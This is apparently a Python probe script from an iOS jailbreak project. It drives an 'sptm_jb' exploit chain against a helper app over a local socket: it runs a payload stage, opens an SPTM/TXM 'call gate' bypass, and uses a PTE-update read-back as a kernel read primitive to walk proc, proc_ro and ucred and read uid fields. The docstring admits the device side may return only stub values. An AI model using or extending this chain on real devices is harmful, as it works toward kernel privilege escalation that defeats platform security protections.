#!/usr/bin/env python3
"""
Attempt the sptm_jb.py kernel-read chain against the SPBY Helper app channel.

Honest scope: kread64 is implemented in sptm_jb as SPTM_UPDATE_PTE read-back.
The on-device app validates stage B magic in simulated scratch only unless the
exploit core is installed — expect getProc/kread to fail or return stub values.
This script records exactly what the wire returns so we do not conflate it with
a real kernel primitive.
"""
import argparse
import json
import socket
import struct
import sys

sys.path.insert(0, str(__import__("pathlib").Path(__file__).resolve().parents[1]))
from sptm_jb import (  # noqa: E402
    APP_DEFAULT_PORT,
    BypassConstraints,
    ExploitChannel,
    KernelElevator,
    SPTMBypass,
    SPTMRequest,
    SPTM_SUCCESS,
    SPTM_UPDATE_PTE,
    SPTM_TXM_HANDOFF,
    SPTM_QUERY_LAYOUT,
    run_stage_b,
    Device,
)


def kread64(bypass: SPTMBypass, kaddr: int) -> int:
    req = SPTMRequest(SPTM_UPDATE_PTE, arg1=kaddr, arg2=0, arg3=0x100 | 8)
    return bypass.ch.call_sptm(req)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=APP_DEFAULT_PORT)
    ap.add_argument("--offsets-json", default="offsets_27.0.1.json")
    args = ap.parse_args()

    device = Device(
        udid="probe",
        model="iPhone14,6",
        name="MiPhone",
        ios="27.0.1",
        build="24A446",
    )
    with open(args.offsets_json) as f:
        offsets = json.load(f)

    channel = ExploitChannel(device, app_host=args.host, app_port=args.port)
    try:
        channel.connect()
        channel.open()
    except Exception as e:
        print(f"connect failed: {e}")
        print("hint: launch VTDraw with -startHelper and iproxy 5350 5350 -u <UDID>")
        return 1

    print("[*] stage B (ucred-capture payload + magic readback)")
    try:
        run_stage_b(channel)
    except Exception as e:
        print(f"[!] stage B: {e}")
        return 2

    bypass = SPTMBypass(channel, BypassConstraints(
        level_max=3, has_level_check=True, has_owner_check=True,
        vector="TXM handoff call gate", source="kread_probe",
    ))
    print("[*] opening TXM handoff gate")
    try:
        bypass.open_call_gate()
    except Exception as e:
        print(f"[!] gate: {e}")
        print("[O] app helper returns 0xe0000002 for queryLayout/txmHandoff — not a kernel stub")
        return 3

    proc = channel.call_sptm(SPTMRequest(0x0))
    print(f"[*] getProc (msg 0x0) -> {proc:#x}")

    elevator = KernelElevator(bypass, device, offsets=offsets)
    ucred = proc if elevator.UCRED_DIRECT else 0
    if not elevator.UCRED_DIRECT and proc:
        try:
            proc_ro = kread64(bypass, proc + elevator.PROC_PROC_RO_OFFSET)
            print(f"[*] kread64(proc+0x{elevator.PROC_PROC_RO_OFFSET:x}) -> proc_ro={proc_ro:#x}")
            if proc_ro:
                ucred = kread64(bypass, proc_ro + elevator.PROC_RO_UCRED_OFFSET)
                print(f"[*] kread64(proc_ro+0x{elevator.PROC_RO_UCRED_OFFSET:x}) -> ucred={ucred:#x}")
        except Exception as e:
            print(f"[!] proc chain kread: {e}")

    if ucred:
        for name, off in [("cr_uid", elevator.UCRED_UID_OFFSET),
                          ("cr_ruid", elevator.UCRED_RUID_OFFSET),
                          ("cr_svuid", elevator.UCRED_SVUID_OFFSET)]:
            val = kread64(bypass, ucred + off) & 0xFFFFFFFF
            print(f"[*] kread64(ucred+0x{off:x}) {name} -> {val}")
    else:
        print("[!] no ucred VA — kernel read chain cannot proceed (expected in app-sim mode)")

    # Probe whether UPDATE_PTE read-back is wired at all (fixed XNU header slot).
    probe_addr = 0xfffffff007004000
    raw = kread64(bypass, probe_addr)
    print(f"[*] kread64(probe @ {probe_addr:#x}) -> {raw:#018x}")
    if raw == 0 or raw == 0xFF:
        print("[O] read-back is stub/unimplemented — not a hardware kernel dump")

    channel.close()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
